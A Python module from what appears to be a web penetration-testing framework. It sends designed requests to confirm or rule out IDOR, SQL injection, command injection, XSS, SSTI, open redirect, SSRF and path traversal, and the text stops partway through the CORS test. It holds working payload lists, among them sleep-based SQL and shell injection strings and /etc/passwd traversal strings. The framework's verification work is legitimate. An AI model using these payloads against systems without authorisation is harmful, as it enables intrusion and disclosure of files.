"""Controlled experiments. The model proposes; this module decides.

Every experiment sends designed legs through the gate, reads the stored bytes
and returns one of:
  CONFIRMED  - the evidence demonstrates the claim (protected marker, verified
               state change, evaluated arithmetic, OOB callback, executed JS...)
  DISPROVEN  - deliberately narrow: THIS test did not demonstrate it, under the
               recorded conditions. Never "the endpoint is secure".
  UNRESOLVED - the experiment could not answer its question (broken control,
               transport error, edge block, unstable page). First-class answer.
  MAPPED     - an informational map (verb matrix, reflection contexts, access
               matrix); never a finding on its own.
Verdicts are sealed into the audit chain; non-confirmed ones are written to
the closed-ground ledger with their conditions.
"""
from __future__ import annotations

import json
import re
import secrets
import statistics
import time
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from . import audit, db, events, fingerprint, ledger
from .gate import get_gate, load_blob
from .paths import Eng
from .util import new_id, now, truncate

KINDS = {
    "triad": "Authorisation triad: positive control (own object + planted marker), negative control (missing "
             "object), test (other tenant's object). CONFIRMED only on the protected marker or a read-back state change.",
    "unauth": "Replay an authenticated request with NO session (or with a guard header/field removed).",
    "param-read": "Is a parameter even read? present vs absent vs malformed.",
    "verbs": "Verb matrix (GET/POST/PUT/PATCH/DELETE/OPTIONS/HEAD) - a GET-only sweep misses POST-only actions.",
    "sqli-bool": "Boolean differential with two independent payload pairs and a stability check.",
    "time": "Time-based differential (SQLi / command injection) with alternating controls and 2x scaling.",
    "xss-reflect": "Reflection-context map for a canary; never a finding alone.",
    "xss-browser": "Headless Chromium validator: CONFIRMED only when the payload actually executes.",
    "ssti": "Two independent random arithmetic probes must both evaluate.",
    "redirect": "Open redirect: Location header must point at an attacker-controlled canary host.",
    "ssrf-oob": "Inject an out-of-band URL; CONFIRMED only when the OOB server sees the callback.",
    "traversal": "File-read signature must appear and must be absent from the baseline.",
    "cors": "Arbitrary Origin reflected + credentials + sensitive marker in the credentialed response.",
    "cache-poison": "Unkeyed input reflected, then served to a clean request with the same cache key.",
    "cache-deception": "Private marker served to an anonymous request on a cacheable-looking path.",
    "host-header": "Host / X-Forwarded-Host canary reflection map.",
    "descriptor": "Decode a client-carried blob; mutate it keeping any signature; triad against a protected marker.",
    "jwt": "alg:none / stripped signature / claim tampering against positive + negative controls.",
    "race": "Last-byte-synchronised burst, then a read-back that must breach a stated invariant.",
    "matrix": "Access matrix across sessions (baseline learning before authz testing).",
}


# ------------------------------------------------------------------ helpers
def _hdrs(h: Any) -> list[tuple[str, str]]:
    out = []
    if isinstance(h, dict):
        return [(k, str(v)) for k, v in h.items()]
    for item in h or []:
        if isinstance(item, (list, tuple)) and len(item) == 2:
            out.append((str(item[0]), str(item[1])))
        elif isinstance(item, str) and ":" in item:
            k, v = item.split(":", 1)
            out.append((k.strip(), v.strip()))
    return out


def _body(b: Any) -> bytes | None:
    if b is None or b == "":
        return None
    if isinstance(b, bytes):
        return b
    if isinstance(b, (dict, list)):
        return json.dumps(b).encode()
    return str(b).encode()


def _ctx(kind: str, p: dict) -> dict:
    return {"kind": kind, "thesis": p.get("thesis") or KINDS.get(kind, kind), "target": p.get("target") or p.get("url")
            or (p.get("test") or {}).get("url", ""), "bug_class": p.get("bug_class") or kind,
            "round_id": p.get("round_id"), "agent": p.get("agent") or "agent", "model": p.get("model") or "",
            "markers": {k: p.get(k) for k in ("pos_marker", "prot_marker", "marker") if p.get(k)}, "params": p}


def _leg(eng: Eng, name: str, spec: dict, ctx: dict) -> dict:
    g = get_gate(eng)
    res = g.probe((spec.get("method") or "GET").upper(), spec["url"], _hdrs(spec.get("headers")),
                  _body(spec.get("body")), session=spec.get("session") or None, follow=bool(spec.get("follow")),
                  label=f"{ctx['kind']}:{name}", round_id=ctx.get("round_id"), actor=ctx.get("agent") or "agent",
                  echo_extra=spec.get("echo"))
    op = res["op"]
    text = fingerprint.body_text(op.get("resp_headers"), load_blob(eng, op.get("resp_body_sha"))) if op.get("status") else ""
    return {"name": name, "op": op["id"], "status": op.get("status"), "len": op.get("resp_len"),
            "fp": op.get("body_fp"), "origin": op.get("origin"), "error": op.get("error"),
            "elapsed_ms": op.get("elapsed_ms"), "headers": op.get("resp_headers") or [], "_text": text}


def _reached(leg: dict) -> bool:
    return leg.get("origin") in ("reached", "likely")


def _norm(leg: dict, extra: list | None = None) -> str:
    return fingerprint.normalize(leg.get("_text", ""), extra)


def _finish(eng: Eng, ctx: dict, verdict: str, code: str, reason: str, legs: list[dict],
            measurements: dict | None = None) -> dict:
    vid = new_id("V", 3)
    clean_legs = [{k: v for k, v in l.items() if not k.startswith("_") and k != "headers"} for l in legs]
    rec = {"id": vid, "ts": now(), "kind": ctx["kind"], "bug_class": ctx["bug_class"], "thesis": ctx["thesis"],
           "target": ctx["target"], "verdict": verdict, "reason": reason, "reason_code": code, "legs": clean_legs,
           "markers": ctx.get("markers", {}), "params": {k: v for k, v in ctx["params"].items()
                                                         if k not in ("thesis", "agent", "model")},
           "measurements": measurements or {}, "round_id": ctx.get("round_id"), "agent": ctx.get("agent"),
           "model": ctx.get("model")}
    db.insert(eng, "verdicts", rec)
    sealed = audit.append(eng, ctx.get("agent") or "agent", "verdict.sealed",
                          {"verdict_id": vid, "kind": ctx["kind"], "verdict": verdict, "code": code,
                           "ops": [l.get("op") for l in clean_legs]})
    if sealed:
        db.update(eng, "verdicts", "id", vid, {"sealed": 1})
    rec["sealed"] = 1 if sealed else 0
    if verdict in ("DISPROVEN", "UNRESOLVED"):
        ledger.add(eng, bug_class=ctx["bug_class"], target=ctx["target"], thesis=ctx["thesis"], verdict=verdict,
                   conditions={"reason": reason, "code": code, "legs": [{k: l.get(k) for k in
                                                                         ("name", "op", "status", "fp", "origin")}
                                                                        for l in clean_legs],
                               "sessions": sorted({str((ctx['params'].get(x) or {}).get('session'))
                                                   for x in ('positive', 'negative', 'test')
                                                   if isinstance(ctx['params'].get(x), dict)})},
                   method=ctx["kind"], op_ids=[l.get("op") for l in clean_legs], verdict_ids=[vid],
                   reopen_if="controls fixed / new auth context / new code deployed" if verdict == "UNRESOLVED"
                   else "different construction, role, tenant, verb or content-type",
                   agent=ctx.get("agent") or "")
    lvl = {"CONFIRMED": "success", "DISPROVEN": "info", "UNRESOLVED": "warn"}.get(verdict, "info")
    events.emit(eng, "verdict", f"{vid} {verdict} [{ctx['kind']}] {truncate(ctx['thesis'], 120)} - {reason[:160]}",
                {"id": vid, "verdict": verdict, "kind": ctx["kind"]}, actor=ctx.get("agent") or "agent", level=lvl)
    return rec


def _transport_fail(legs: list[dict]) -> dict | None:
    for l in legs:
        if l.get("error") or l.get("status") is None:
            return l
    return None


def set_param(url: str, body: Any, param: str, value: str | None, mode: str = "replace",
              where: str = "auto") -> tuple[str, Any]:
    """Return (url, body) with `param` replaced/appended/removed in query, form or JSON."""
    u = urlsplit(url)
    q = parse_qsl(u.query, keep_blank_values=True)
    in_query = any(k == param for k, _ in q)
    if where == "query" or (where == "auto" and (in_query or not body)):
        newq = []
        found = False
        for k, v in q:
            if k == param:
                found = True
                if mode == "remove":
                    continue
                newq.append((k, v + value if mode == "append" and value is not None else (value or "")))
            else:
                newq.append((k, v))
        if not found and mode != "remove":
            newq.append((param, value or ""))
        return urlunsplit((u.scheme, u.netloc, u.path, urlencode(newq, safe="/:'\"<>{}$*()|;!@,"), u.fragment)), body
    if isinstance(body, (dict, list)) or (isinstance(body, str) and body.strip()[:1] in "{["):
        data = body if isinstance(body, (dict, list)) else json.loads(body)
        cur = data
        parts = param.split(".")
        for pp in parts[:-1]:
            cur = cur.setdefault(pp, {}) if isinstance(cur, dict) else cur
        last = parts[-1]
        if isinstance(cur, dict):
            if mode == "remove":
                cur.pop(last, None)
            elif mode == "append":
                cur[last] = f"{cur.get(last, '')}{value}"
            else:
                cur[last] = value
        return url, data
    form = parse_qsl(body or "", keep_blank_values=True)
    out, found = [], False
    for k, v in form:
        if k == param:
            found = True
            if mode == "remove":
                continue
            out.append((k, v + value if mode == "append" and value is not None else (value or "")))
        else:
            out.append((k, v))
    if not found and mode != "remove":
        out.append((param, value or ""))
    return url, urlencode(out)


def _spec(p: dict, **over) -> dict:
    s = {"method": p.get("method", "GET"), "url": p["url"], "headers": p.get("headers"), "body": p.get("body"),
         "session": p.get("session")}
    s.update({k: v for k, v in over.items()})
    return s


# ------------------------------------------------------------------ triad
def triad(eng: Eng, p: dict) -> dict:
    """Exactly the article's verdict ordering. Controls first; confirmation
    branches before DISPROVEN (a write that landed often looks like a 404)."""
    ctx = _ctx("triad", p)
    ctx["bug_class"] = p.get("bug_class") or "authz-idor"
    pos_m, prot_m = p.get("pos_marker"), p.get("prot_marker")
    if not pos_m or not prot_m:
        raise ValueError("triad needs --pos-marker (planted in YOUR object) and --prot-marker (planted in the "
                         "OTHER tenant's object) registered before the test")
    verify = p.get("verify")
    pre = _leg(eng, "verify-before", verify, ctx) if verify else None
    pos = _leg(eng, "positive", p["positive"], ctx)
    neg = _leg(eng, "negative", p["negative"], ctx)
    test = _leg(eng, "test", p["test"], ctx)
    post = _leg(eng, "verify-after", verify, ctx) if verify else None
    legs = [x for x in (pre, pos, neg, test, post) if x]
    bad = _transport_fail([pos, neg, test] + ([pre, post] if verify else []))
    if bad:
        return _finish(eng, ctx, "UNRESOLVED", "transport", f"leg '{bad['name']}' errored ({bad.get('error')}): "
                       "nothing was learned", legs)
    if not fingerprint.contains(pos["_text"], pos_m):
        return _finish(eng, ctx, "UNRESOLVED", "positive-control-failed",
                       f"positive control did not return the planted marker {pos_m!r} (status {pos['status']}); a "
                       "non-empty 401/error/login page is NOT a working control", legs)
    if pos["fp"] == neg["fp"]:
        return _finish(eng, ctx, "UNRESOLVED", "controls-indistinguishable",
                       "positive and negative controls have the same body fingerprint; the experiment cannot tell "
                       "'exists' from 'missing'", legs)
    if fingerprint.contains(neg["_text"], prot_m):
        return _finish(eng, ctx, "UNRESOLVED", "marker-not-protected",
                       f"the protected marker {prot_m!r} appears in the missing-resource response; it was never protected",
                       legs)
    if verify:
        expect = verify.get("expect") or p.get("expect")
        if expect and fingerprint.contains(pre["_text"], expect):
            return _finish(eng, ctx, "UNRESOLVED", "state-already-present",
                           f"the expected change {expect!r} was already present before the write", legs)
        if expect and fingerprint.contains(post["_text"], expect):
            return _finish(eng, ctx, "CONFIRMED", "state-change-verified",
                           f"read-back through an authorised channel shows {expect!r} written by the test leg "
                           "(a success status on the write itself was not used as proof)", legs)
    if fingerprint.contains(test["_text"], prot_m):
        return _finish(eng, ctx, "CONFIRMED", "protected-marker-returned",
                       f"test leg returned {prot_m!r}, a value that exists only inside the other tenant", legs)
    if test["fp"] == neg["fp"]:
        if not (_reached(test) and _reached(neg)):
            return _finish(eng, ctx, "UNRESOLVED", "edge-or-unknown-origin",
                           "test matches the missing-resource body, but the stored headers do not show both legs "
                           "reached the application (edge/WAF or static handler could answer identically)", legs)
        return _finish(eng, ctx, "DISPROVEN", "matches-missing-resource",
                       "test leg is fingerprint-identical to a missing resource and both legs reached the app. "
                       "Narrow meaning: THIS request did not demonstrate access - not 'the endpoint authorises "
                       "correctly'. Try other verbs, the write side, bulk/export paths, other id formats.", legs)
    return _finish(eng, ctx, "UNRESOLVED", "different-but-no-marker",
                   "test differs from the missing-resource control but carries no protected marker; investigate "
                   "(different object shape? partial leak? error page?) before claiming anything", legs)


# ------------------------------------------------------------------ unauth / absent case
def unauth(eng: Eng, p: dict) -> dict:
    ctx = _ctx("unauth", p)
    ctx["bug_class"] = p.get("bug_class") or "unauth-access"
    marker = p.get("marker")
    if not marker:
        raise ValueError("unauth needs --marker: a value only an authenticated caller should get back")
    authed = _leg(eng, "authed", _spec(p), ctx)
    strip = [h.lower() for h in (p.get("strip_headers") or [])]
    hdrs = [(k, v) for k, v in _hdrs(p.get("headers")) if k.lower() not in strip]
    url, body = p["url"], p.get("body")
    for f in p.get("strip_fields") or []:
        url, body = set_param(url, body, f, None, "remove")
    anon_session = p.get("session") if (strip or p.get("strip_fields")) and not p.get("drop_session", True) else None
    anon = _leg(eng, "absent", {"method": p.get("method", "GET"), "url": url, "headers": hdrs, "body": body,
                                "session": anon_session}, ctx)
    legs = [authed, anon]
    bad = _transport_fail(legs)
    if bad:
        return _finish(eng, ctx, "UNRESOLVED", "transport", f"{bad['name']} errored: {bad.get('error')}", legs)
    if not fingerprint.contains(authed["_text"], marker):
        return _finish(eng, ctx, "UNRESOLVED", "control-failed",
                       f"the authenticated control did not return {marker!r}; fix the session or marker first", legs)
    if fingerprint.contains(anon["_text"], marker):
        what = "no session at all" if not anon_session else f"guards removed ({', '.join(strip + list(p.get('strip_fields') or []))})"
        return _finish(eng, ctx, "CONFIRMED", "absent-case-returns-data",
                       f"with {what} the response still returned {marker!r}", legs)
    if not _reached(anon):
        return _finish(eng, ctx, "UNRESOLVED", "edge-or-unknown-origin",
                       "the absent-case response may have been answered at the edge; inconclusive", legs)
    return _finish(eng, ctx, "DISPROVEN", "absent-case-denied",
                   "the absent case reached the app and did not return the marker (narrow: this path/verb only)", legs)


# ------------------------------------------------------------------ param read
def param_read(eng: Eng, p: dict) -> dict:
    ctx = _ctx("param-read", p)
    prm = p["param"]
    present = _leg(eng, "present", _spec(p), ctx)
    u1, b1 = set_param(p["url"], p.get("body"), prm, None, "remove")
    absent = _leg(eng, "absent", _spec(p, url=u1, body=b1), ctx)
    junk = "m0n" + secrets.token_hex(3) + "~%%{{"
    u2, b2 = set_param(p["url"], p.get("body"), prm, junk, "replace")
    mal = _leg(eng, "malformed", _spec(p, url=u2, body=b2, echo=[junk]), ctx)
    legs = [present, absent, mal]
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    fps = {present["fp"], absent["fp"], mal["fp"]}
    if len(fps) == 1:
        return _finish(eng, ctx, "DISPROVEN", "parameter-ignored",
                       f"identical responses with '{prm}' present, absent and malformed: probably not read on this "
                       "path (does not prove it is never read)", legs)
    return _finish(eng, ctx, "CONFIRMED", "parameter-read",
                   f"'{prm}' changes the response ({len(fps)} distinct fingerprints)", legs,
                   {"fps": [present["fp"], absent["fp"], mal["fp"]]})


# ------------------------------------------------------------------ verbs
def verbs(eng: Eng, p: dict) -> dict:
    ctx = _ctx("verbs", p)
    legs = []
    for m in p.get("methods") or ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"]:
        legs.append(_leg(eng, m, _spec(p, method=m, body=p.get("body") if m in ("POST", "PUT", "PATCH") else None), ctx))
    table = {l["name"]: {"status": l["status"], "len": l["len"], "fp": l["fp"],
                         "allow": fingerprint.hdr(l["headers"], "allow")} for l in legs}
    return _finish(eng, ctx, "MAPPED", "verb-matrix", "verb matrix recorded (informational)", legs, {"matrix": table})


# ------------------------------------------------------------------ sqli boolean
BOOL_PAIRS = {
    "string": [("' AND '1'='1", "' AND '1'='2"), ("'||'", "'|'"), ("' AND 'm0n'='m0n", "' AND 'm0n'='n0m")],
    "numeric": [(" AND 1=1", " AND 1=2"), ("-0", "-1"), ("*1", "*0")],
}


def sqli_bool(eng: Eng, p: dict) -> dict:
    ctx = _ctx("sqli-bool", p)
    ctx["bug_class"] = p.get("bug_class") or "sqli"
    prm, kind = p["param"], p.get("type", "string")
    pairs = p.get("pairs") or BOOL_PAIRS.get(kind, BOOL_PAIRS["string"])[:2]
    b1 = _leg(eng, "baseline-1", _spec(p), ctx)
    b2 = _leg(eng, "baseline-2", _spec(p), ctx)
    legs = [b1, b2]
    allp = [x for pair in pairs for x in pair]
    base = _norm(b1, allp)
    stable = fingerprint.similarity(base, _norm(b2, allp))
    results = []
    for i, (tp, fpay) in enumerate(pairs, 1):
        ut, bt = set_param(p["url"], p.get("body"), prm, tp, "append")
        uf, bf = set_param(p["url"], p.get("body"), prm, fpay, "append")
        lt = _leg(eng, f"true-{i}", _spec(p, url=ut, body=bt, echo=[tp]), ctx)
        lf = _leg(eng, f"false-{i}", _spec(p, url=uf, body=bf, echo=[fpay]), ctx)
        legs += [lt, lf]
        st = fingerprint.similarity(base, _norm(lt, allp))
        sf = fingerprint.similarity(base, _norm(lf, allp))
        results.append({"pair": i, "true_sim": round(st, 4), "false_sim": round(sf, 4), "true_status": lt["status"],
                        "false_status": lf["status"]})
    meas = {"baseline_stability": round(stable, 4), "pairs": results}
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs, meas)
    if stable < 0.97:
        return _finish(eng, ctx, "UNRESOLVED", "unstable-baseline",
                       f"two identical baselines are only {stable:.2%} similar; the page is too dynamic for a "
                       "boolean differential (try a stabler endpoint or time-based)", legs, meas)
    diff_ok = [r for r in results if r["true_sim"] >= 0.97 and r["false_sim"] < 0.9]
    if len(diff_ok) == len(results) and len(results) >= 2:
        return _finish(eng, ctx, "CONFIRMED", "boolean-differential",
                       f"{len(results)} independent payload pairs: TRUE matches the baseline, FALSE diverges "
                       "(precondition for SQL injection demonstrated; nothing extracted)", legs, meas)
    if all(r["true_sim"] >= 0.97 and r["false_sim"] >= 0.97 for r in results) and _reached(b1):
        return _finish(eng, ctx, "DISPROVEN", "no-differential",
                       "TRUE and FALSE conditions both match the baseline for every pair (narrow: these "
                       "constructions, this parameter, this content-type)", legs, meas)
    return _finish(eng, ctx, "UNRESOLVED", "inconsistent",
                   "pairs disagree (input validation, WAF or partial differential); do not claim", legs, meas)


# ------------------------------------------------------------------ time based
TIME_TEMPLATES = {
    "mysql": "' AND SLEEP({S})-- -", "postgres": "';SELECT pg_sleep({S})--", "mssql": "';WAITFOR DELAY '0:0:{S}'--",
    "oracle": "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{S})--", "sqlite": "' AND 1=randomblob({S}00000000)--",
    "cmd-unix": "$(sleep {S})", "cmd-pipe": "|sleep {S}", "cmd-win": "& timeout /T {S} &",
}


def time_based(eng: Eng, p: dict) -> dict:
    ctx = _ctx("time", p)
    ctx["bug_class"] = p.get("bug_class") or ("cmdi" if str(p.get("template", "")).startswith(("$", "|", "&", ";"))
                                              else "sqli")
    prm = p["param"]
    tpl = p.get("template") or TIME_TEMPLATES.get(p.get("flavor", "mysql"), TIME_TEMPLATES["mysql"])
    S = max(2, min(int(p.get("delay", 5)), 10))  # capped: this is not a DoS
    rounds = max(2, min(int(p.get("rounds", 3)), 5))
    legs, ctrl, slow = [], [], []
    for i in range(rounds):
        uc, bc = set_param(p["url"], p.get("body"), prm, tpl.replace("{S}", "0"), "append")
        ud, bd = set_param(p["url"], p.get("body"), prm, tpl.replace("{S}", str(S)), "append")
        lc = _leg(eng, f"control-{i + 1}", _spec(p, url=uc, body=bc), ctx)
        ld = _leg(eng, f"delay-{i + 1}", _spec(p, url=ud, body=bd), ctx)
        legs += [lc, ld]
        ctrl.append(lc["elapsed_ms"] or 0)
        slow.append(ld["elapsed_ms"] or 0)
    u2, b2 = set_param(p["url"], p.get("body"), prm, tpl.replace("{S}", str(S * 2)), "append")
    l2 = _leg(eng, "delay-2x", _spec(p, url=u2, body=b2), ctx)
    legs.append(l2)
    meas = {"delay_s": S, "control_ms": ctrl, "delayed_ms": slow, "double_ms": l2["elapsed_ms"],
            "control_median": statistics.median(ctrl)}
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored/timed out (timeouts are not proof)", legs, meas)
    cmax = max(ctrl)
    if min(slow) >= cmax + 800 * S and (l2["elapsed_ms"] or 0) >= cmax + 1600 * S:
        return _finish(eng, ctx, "CONFIRMED", "time-differential-scales",
                       f"every delayed leg >= control max + {0.8 * S:.1f}s and the 2x leg scaled - injected "
                       "delay is being executed (precondition demonstrated; nothing extracted, no shell)", legs, meas)
    if max(slow) < cmax + 300 * S and _reached(legs[0]):
        return _finish(eng, ctx, "DISPROVEN", "no-time-differential",
                       "delayed legs are indistinguishable from controls (narrow: this template/flavour)", legs, meas)
    return _finish(eng, ctx, "UNRESOLVED", "noisy-timing", "timing differs but not consistently or did not scale", legs, meas)


# ------------------------------------------------------------------ xss
def xss_reflect(eng: Eng, p: dict) -> dict:
    ctx = _ctx("xss-reflect", p)
    ctx["bug_class"] = p.get("bug_class") or "xss"
    tok = "m0n" + secrets.token_hex(4)
    canary = tok + "\"'<x>`"
    u, b = set_param(p["url"], p.get("body"), p["param"], canary, p.get("mode", "replace"))
    leg = _leg(eng, "canary", _spec(p, url=u, body=b), ctx)
    legs = [leg]
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "leg errored", legs)
    text = leg["_text"]
    ctype = (fingerprint.hdr(leg["headers"], "content-type") or "").lower()
    contexts = []
    for m in re.finditer(re.escape(tok), text):
        seg = text[m.start(): m.start() + len(canary) + 12]
        before = text[max(0, m.start() - 200): m.start()]
        survived = {c: (c in seg[len(tok):len(tok) + 8]) for c in ['"', "'", "<", ">", "`"]}
        if re.search(r"<script[^>]*>[^<]*$", before, re.I):
            cx = "script-block"
        elif re.search(r"=\s*[\"'][^\"']*$", before):
            cx = "attribute-quoted"
        elif re.search(r"<[a-z][^>]*$", before, re.I):
            cx = "tag-unquoted"
        elif re.search(r"<!--(?:(?!-->).)*$", before, re.S):
            cx = "html-comment"
        else:
            cx = "html-text"
        contexts.append({"context": cx, "survived": survived})
    meas = {"token": tok, "content_type": ctype, "reflections": contexts[:20]}
    if not contexts:
        return _finish(eng, ctx, "DISPROVEN", "no-reflection",
                       "canary not reflected in this response (narrow: this param, this response; stored/DOM "
                       "paths untested)", legs, meas)
    if "html" not in ctype:
        return _finish(eng, ctx, "MAPPED", "reflected-non-html",
                       f"reflected, but served as {ctype or 'unknown type'} (usually not exploitable on its own)",
                       legs, meas)
    return _finish(eng, ctx, "MAPPED", "reflection-contexts",
                   f"{len(contexts)} reflection(s); build a context-appropriate payload and prove execution with "
                   "`m0n exp xss-browser`", legs, meas)


def xss_browser(eng: Eng, p: dict) -> dict:
    ctx = _ctx("xss-browser", p)
    ctx["bug_class"] = p.get("bug_class") or "xss"
    from . import browser
    tok = p.get("token") or ("m0n" + secrets.token_hex(4))
    url = p["url"].replace("{TOKEN}", tok)
    pre = _leg(eng, "page", {"method": "GET", "url": url, "session": p.get("session")}, ctx)
    res = browser.validate_xss(eng, url, tok, session=p.get("session"), wait_ms=int(p.get("wait_ms", 2500)))
    meas = {"token": tok, "browser": res}
    if res.get("error"):
        return _finish(eng, ctx, "UNRESOLVED", "browser-unavailable", res["error"], [pre], meas)
    if res.get("executed"):
        return _finish(eng, ctx, "CONFIRMED", "js-executed",
                       f"Chromium executed the payload: {res.get('signal')} carrying token {tok}", [pre], meas)
    return _finish(eng, ctx, "DISPROVEN", "no-execution",
                   "payload did not execute in headless Chromium (narrow: this payload/browser/CSP state)", [pre], meas)


# ------------------------------------------------------------------ ssti
SSTI_TEMPLATES = ["{{A*B}}", "${A*B}", "<%= A*B %>", "#{A*B}", "{{=A*B}}", "[[${A*B}]]", "@(A*B)", "${{A*B}}",
                  "{A*B}", "*{A*B}", "{{ A*B }}"]


def ssti(eng: Eng, p: dict) -> dict:
    ctx = _ctx("ssti", p)
    ctx["bug_class"] = p.get("bug_class") or "ssti"
    base = _leg(eng, "baseline", _spec(p), ctx)
    legs, hits = [base], []
    for tpl in p.get("templates") or SSTI_TEMPLATES:
        a, b = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
        prod = str(a * b)
        payload = tpl.replace("A", str(a)).replace("B", str(b))
        u, bd = set_param(p["url"], p.get("body"), p["param"], payload, p.get("mode", "replace"))
        l = _leg(eng, f"probe {tpl}", _spec(p, url=u, body=bd), ctx)
        legs.append(l)
        if prod in l["_text"] and prod not in base["_text"]:
            a2, b2 = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
            u2, bd2 = set_param(p["url"], p.get("body"), p["param"],
                                tpl.replace("A", str(a2)).replace("B", str(b2)), p.get("mode", "replace"))
            l2 = _leg(eng, f"confirm {tpl}", _spec(p, url=u2, body=bd2), ctx)
            legs.append(l2)
            if str(a2 * b2) in l2["_text"]:
                hits.append({"template": tpl, "products": [prod, str(a2 * b2)]})
                break
    meas = {"hits": hits}
    if hits:
        return _finish(eng, ctx, "CONFIRMED", "expression-evaluated",
                       f"template {hits[0]['template']} evaluated two independent random products "
                       f"{hits[0]['products']} - stopping at the precondition (no code execution attempted)",
                       legs, meas)
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs, meas)
    return _finish(eng, ctx, "DISPROVEN", "no-evaluation",
                   "no template syntax evaluated (narrow: these syntaxes; error-based/blind SSTI untested)", legs, meas)


# ------------------------------------------------------------------ open redirect
def redirect(eng: Eng, p: dict) -> dict:
    ctx = _ctx("redirect", p)
    ctx["bug_class"] = p.get("bug_class") or "open-redirect"
    canary = f"m0n-{secrets.token_hex(3)}.invalid"
    legs = []
    for v in p.get("variants") or [f"https://{canary}/x", f"//{canary}/x", f"/\\{canary}/x", f"https:{canary}",
                                   f"/%09/{canary}", f"https://{canary}%2f%2e%2e"]:
        u, b = set_param(p["url"], p.get("body"), p["param"], v, "replace")
        l = _leg(eng, f"variant {v}", _spec(p, url=u, body=b), ctx)
        legs.append(l)
        loc = fingerprint.hdr(l["headers"], "location") or ""
        if canary in loc and l["status"] in (301, 302, 303, 307, 308):
            lo = loc.strip()
            if lo.startswith("//"):
                norm = "https:" + lo
            elif lo.startswith(("/\\", "\\\\", "\\/")):
                norm = "https://" + lo[2:]          # browsers normalise these to protocol-relative
            elif re.match(r"(?i)^https?:(?!//)", lo):
                norm = "https://" + lo.split(":", 1)[1].lstrip("/\\")
            elif "://" in lo:
                norm = lo
            else:
                norm = "https://same-origin.invalid" + (lo if lo.startswith("/") else "/" + lo)
            host = (urlsplit(norm.replace("\\", "/")).hostname or "").lower()
            if host == canary or host.endswith("." + canary):
                return _finish(eng, ctx, "CONFIRMED", "location-to-canary",
                               f"{l['status']} Location: {loc[:160]} points at attacker-controlled host {canary} "
                               "(alone this is usually low; chain it into OAuth/SSO token theft for impact)",
                               legs, {"canary": canary})
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    js = [l for l in legs if canary in l["_text"]]
    if js:
        return _finish(eng, ctx, "MAPPED", "body-reflection", "canary appears in the body (meta/JS redirect?) - "
                       "prove navigation in a browser before claiming", legs, {"canary": canary})
    return _finish(eng, ctx, "DISPROVEN", "no-redirect", "no variant produced a Location to the canary", legs)


# ------------------------------------------------------------------ ssrf (oob)
def ssrf_oob(eng: Eng, p: dict) -> dict:
    ctx = _ctx("ssrf-oob", p)
    ctx["bug_class"] = p.get("bug_class") or "ssrf"
    from . import oob
    tok = oob.new_token(eng, purpose=f"ssrf {p['url'][:80]}")
    if not tok:
        return _finish(eng, ctx, "UNRESOLVED", "no-oob", "no OOB server configured/running (`m0n oob status`)", [])
    legs = []
    for v in p.get("variants") or [f"http://{tok['domain']}/m0n", f"https://{tok['domain']}/m0n", tok["domain"]]:
        u, b = set_param(p["url"], p.get("body"), p["param"], v, p.get("mode", "replace"))
        legs.append(_leg(eng, f"inject {v[:40]}", _spec(p, url=u, body=b), ctx))
    hits = oob.wait(eng, tok["token"], seconds=int(p.get("wait", 20)))
    meas = {"oob": tok, "interactions": hits[:10]}
    if hits:
        protos = sorted({h.get("protocol", "?") for h in hits})
        return _finish(eng, ctx, "CONFIRMED", "oob-callback",
                       f"OOB server received {len(hits)} interaction(s) ({', '.join(protos)}) for this unique token "
                       "- server-side fetch demonstrated. DNS-only is weaker than HTTP; do not pivot internally "
                       "without explicit program permission.", legs, meas)
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs, meas)
    return _finish(eng, ctx, "DISPROVEN", "no-callback",
                   "no callback within the wait window (narrow: async fetchers may call back later - re-poll "
                   "`m0n oob poll`)", legs, meas)


# ------------------------------------------------------------------ traversal
TRAVERSAL = [("../../../../../../etc/passwd", r"root:[x*]?:0:0:"), ("..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", r"root:[x*]?:0:0:"),
             ("....//....//....//....//etc/passwd", r"root:[x*]?:0:0:"), ("/etc/passwd", r"root:[x*]?:0:0:"),
             ("..\\..\\..\\..\\windows\\win.ini", r"\[(?:fonts|extensions)\]"),
             ("%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", r"root:[x*]?:0:0:")]


def traversal(eng: Eng, p: dict) -> dict:
    ctx = _ctx("traversal", p)
    ctx["bug_class"] = p.get("bug_class") or "path-traversal"
    base = _leg(eng, "baseline", _spec(p), ctx)
    legs = [base]
    for payload, sig in p.get("payloads") or TRAVERSAL:
        u, b = set_param(p["url"], p.get("body"), p["param"], payload, p.get("mode", "replace"))
        l = _leg(eng, f"read {payload[:30]}", _spec(p, url=u, body=b), ctx)
        legs.append(l)
        if re.search(sig, l["_text"]) and not re.search(sig, base["_text"]):
            return _finish(eng, ctx, "CONFIRMED", "file-signature",
                           f"file-read signature /{sig}/ appeared for {payload!r} and is absent from the baseline "
                           "(do not read further files than needed to prove it)", legs)
    if _transport_fail(legs):
        return _finish(eng, ctx, "UNRESOLVED", "transport", "a leg errored", legs)
    return _finish(eng, ctx, "DISPROVEN", "no-signature", "no file signature surfaced (narrow: these encodings)", legs)


# ------------------------------------------------------------------ cors
def cors(eng: Eng, p: dict) -> dict:
    ctx = _ctx("cors", p)
    ctx["bug_class"] = p.get("bug_class") or "cors"
    origin = f"https://m0n-{secrets.token_hex(3)}.example"
    h = _hdrs(p.get("headers")) + [("Origin", origin)]
    l = _leg(eng, "evil-origin", _spec(p, headers=h), ctx)
    ln = _leg(eng, "null-origin", _spec(p, headers=_hdrs(p.get("headers")) + [("Origin", "null")]), ctx)
    legs = [l, ln]
    if _transport_fail(legs):
